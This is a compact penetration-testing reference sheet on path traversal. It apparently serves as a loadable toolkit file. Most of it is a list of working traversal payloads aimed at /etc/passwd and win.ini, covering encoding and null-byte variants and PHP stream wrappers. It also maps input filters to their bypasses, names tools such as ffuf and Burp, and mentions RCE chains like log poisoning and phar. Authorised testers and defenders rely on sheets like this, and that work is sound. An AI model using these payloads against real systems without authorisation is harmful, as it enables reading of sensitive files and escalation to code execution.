# path-traversal — Reference: payloads, filters, wrappers

Load on demand. CWE-22, WSTG INPV-07 (path traversal), PortSwigger path traversal topic.

## Payload ladder (adjust depth)

```
../../../etc/passwd
..\..\..\windows\win.ini        (Windows)
....//....//....//etc/passwd     (single-strip filter)
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f (URL-encoded)   %252e%252e%252f (double-encoded)
%c0%af%c0%ae%c0%ae/ (overlong UTF-8)   ..;/ (IIS)
../../../etc/passwd%00.png        (null byte, legacy PHP<5.3.4 / Perl)
/etc/passwd (absolute)
php://filter/convert.base64-encode/resource=index.php
file:///etc/passwd   zip://upload.zip#inner.txt   phar://... (PHP)
```

## Filter → bypass mapping

- Blacklist `../` → `....//`, encodings, mixed separators
- Extension whitelist → null byte (legacy), wrapper, or append `%00`/`.` tricks
- Regex anchored `^files/` → absolute path or `files/../../`
- Normalization (decodes once) → double-encode

## Tools

ffuf (param fuzzing with traversal wordlist), curl for manual, Burp Repeater, CyberChef for encodings.

## Rules

- Read-only proof first; RCE chains (log poisoning, phar, filter chains) only if policy allows, benign payloads.

## Best-in-field reading

See `../RESOURCES.md` (injection).
